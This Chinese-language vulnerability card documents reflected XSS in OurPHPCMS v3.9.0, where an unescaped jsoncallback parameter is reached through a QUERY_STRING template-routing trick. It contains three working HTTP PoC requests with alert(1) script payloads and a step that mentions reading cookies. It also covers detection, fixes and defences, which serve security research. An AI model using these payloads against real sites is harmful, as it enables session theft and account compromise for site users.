---
id: web-generic-xss-ourphpcms-query-string-temptype-jsoncallback-reflected
title: OurPHPCMS 前台 JSONP 回调反射 XSS：QUERY_STRING 经 explode('-') 决定模板分支，jsoncallback 未转义直出（wap/user 三处）
type: scenario
domain: web
path: web/generic/xss
technique: ourphpcms-query-string-temptype-jsoncallback-reflected-xss
aliases:
- OurPHPCMS XSS
- ourphp jsoncallback XSS
- QUERY_STRING explode 模板分支
- userpassword.html XSS
- reg.html XSS
- telcode jsoncallback
tags:
- xss
- reflected
- jsonp
- php
- cms
- query-string
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
affected_versions: v3.9.0 (20211202)
verification:
  verified_by: verifier-V716
  verified_at: '2026-11-14T01:38:35+08:00'
  notes: 已对照原文及本地 61 图/远程 31 图核对：QUERY_STRING explode 路由、wap/user 三处 jsoncallback 直出与图 11/21/29 弹窗、userreg introducer 会话干扰均一致；未本机复跑。
---

## 一句话结论

OurPHPCMS v3.9.0 前台 `/client/wap/` 与 `/client/user/` 的入口把 `$_SERVER['QUERY_STRING']` 按 `-` 拆分成 `$ourphp_weburl`，数组第 2 段被当作 `$temptype` 送入 `ourphp_template.class.php` 的 `switch` 选择要 include 的类；`userpassword.html`/`password.html`/`reg.html` 三个 case 引入的类在参数缺失时会执行 `echo $_GET['jsoncallback'] . "(".json_encode($msg).")";`，`jsoncallback` 未经任何转义直接进入 `text/html` 响应，构造 `?jsoncallback=<script>alert(1)</script>-userpassword.html` 即可在三处触发反射型 XSS。

## 原理

- **QUERY_STRING 拆分成路由参数**：`client/wap/ourphp_system.class.php`（user 侧同构）执行 `$ourphp_weburl = explode('-', $_SERVER["QUERY_STRING"]);`，随后 `$temptype = empty($ourphp_weburl[1]) ? "cn" : dowith_sql(ourphp_urlcut($ourphp_weburl[1],"html"));`。也就是说，URL 查询串里最后一个 `-` 之后的内容会被当作模板名/分支名，数组第 1 段还会被拼进语言查询。这让攻击者可以把「路由参数」和「业务参数」塞进同一个查询串，路由段用于选择 case，业务段用于控制输出。
- **switch 选类**：`client/wap/ourphp_template.class.php` 对 `$temptype` 做 `switch`，`case "userpassword.html"` 时 `include './ourphp_password.class.php'`；user 侧 `case "password.html"` 引入 `ourphp_password.class.php`、`case "reg.html"` 引入 `ourphp_userreg.class.php`。这些 class 文件本身有 `if(!defined('OURPHPNO')){exit('no!');}` 保护，不能直接访问，必须经入口 include。
- **未转义的 JSONP 输出**：`ourphp_password.class.php` 中 `elseif ($_GET['user'] == 'telcode')` 分支在 `zh`/`username` 为空时执行 `$msg='-1'; echo $_GET['jsoncallback'] . "(".json_encode($msg).")"; exit;`；`ourphp_userreg.class.php` 在 `isset($_GET['reg'])` 或 `isset($_GET['code'])` 分支同样 `echo $_GET['jsoncallback']."(".json_encode($msg).")"; exit;`。`jsoncallback` 被当作 JSONP 回调名原样输出，PHP 默认 `Content-Type: text/html`，`<script>` 标签会被浏览器当 HTML 解析执行。
- **为什么能绕过现有防护**：该 CMS 的防护思路是「敏感操作时再调 `admin_sql`/`dowith_sql`」，而 `jsoncallback` 不在敏感操作路径上；`$temptype` 虽然过了 `dowith_sql`，但攻击串放在 `-` 之前的第 0 段/业务参数里，不需要经过它。代码里也没有对输出做 `htmlspecialchars`。
- **userreg 分支的会话干扰**：若测试时已登录，`$_SESSION['introducer_userid']` 非空会进入 `header("Location: ...&introducer=...")` 并 `exit`，导致 XSS 不触发。文中给出两种解决：补 `introducer` 参数，或删掉整个 Cookie（只删 `introducer_userid=1` 无效）。

## 触发条件

- 目标为 OurPHPCMS v3.9.0（文中实测版本），前台 `/client/wap/`、`/client/user/index.php` 可访问。
- Web 服务器/PHP 默认以 `text/html` 输出，未设置 `X-Content-Type-Options: nosniff` 或严格 CSP。
- 受害者访问构造好的链接（可配合短链/iframe/钓鱼）。
- userreg 分支需要无已登录会话或显式带 `introducer` 参数。

## 利用步骤

1. wap 密码重置点：访问
   `GET /client/wap/?user=telcode&jsoncallback=<script>alert(1)</script>-userpassword.html`
   `QUERY_STRING` 被 `-` 拆成两段，`$temptype="userpassword.html"` 命中 case，`jsoncallback` 原样回显，弹窗。
2. user 密码点：
   `GET /client/user/index.php?user=telcode&jsoncallback=<script>alert(1)</script>-password.html`
3. user 注册点：
   `GET /client/user/index.php?reg=1&code=2&jsoncallback=<script>alert(1)</script>-reg.html`
   若已登录导致跳转，追加 `&introducer=1` 或去掉 Cookie 重试。
4. 验证危害：把 `alert(1)` 换成读取 `document.cookie`/`localStorage` 或发起带凭据请求的脚本，仅在授权环境验证。

## PoC

```http
GET /client/wap/?user=telcode&jsoncallback=%3Cscript%3Ealert(1)%3B%3C%2Fscript%3E-userpassword.html HTTP/1.1
Host: target
```

```http
GET /client/user/index.php?user=telcode&jsoncallback=%3Cscript%3Ealert(1)%3B%3C%2Fscript%3E-password.html HTTP/1.1
Host: target
```

```http
GET /client/user/index.php?reg=1&code=2&jsoncallback=%3Cscript%3Ealert(1)%3B%3C%2Fscript%3E-reg.html&introducer=1 HTTP/1.1
Host: target
Cookie: introducer_userid=1
```

说明：三条 payload 与文中截图一致（图 11/21/29 均为弹窗）；第三条按原文在已登录会话下追加 introducer=1（或删除全部 Cookie）后触发；未在本机复跑。

## 变体与关联

- [[web-generic-xss-jsonp-callback-html-content-type-reflected-xss]]：同一条 `jsoncallback` 未转义 sink（JSONP＋text/html 反射 XSS），该卡是通用 JSONP 发现与利用；本卡补充了 OurPHPCMS 特有的「QUERY_STRING explode 控制模板 case」路由走私步骤与三处具体入口，环境/PoC 不同。
- 变体：`-` 后的模板名可换成 `password.html`/`reg.html` 切换不同类；`jsoncallback` 也可注入 `alert(1)//` 形式的 JS 表达式（若响应按脚本解析）。
- 变体：`$ourphp_weburl[0]` 还会被拼进 `where OP_Lang = '...'` 的 SQL，虽然经过 `dowith_sql` 过滤，仍值得审计是否存在二次注入（本条未验证）。
- 修复：`echo` 前对 `jsoncallback` 做 `htmlspecialchars` 或严格白名单（`^[A-Za-z_$][A-Za-z0-9_$.]*$`）；模板层的 `$temptype` 改用白名单枚举而非 query string 直取。

## 检测与防御

- 检测：请求 `jsoncallback`/`callback` 参数中出现 `<`、`>`、`script`、`svg` 等 HTML 特征；同一 URL 查询串里出现 `-xxx.html` 形式的模板名拼接。
- 检测：响应体出现 `jsoncallback` 值原文回显且 `Content-Type: text/html`。
- 防御：对 JSONP 回调参数做严格标识符白名单；输出加 `htmlspecialchars`；设置 `X-Content-Type-Options: nosniff` 与 CSP；`$temptype` 从固定枚举映射，不接受查询串派生。
- 响应：排查访问日志中带 `<script` 的请求与 Referer，评估会话 Cookie 泄露与 CSRF 风险，必要时轮换会话。
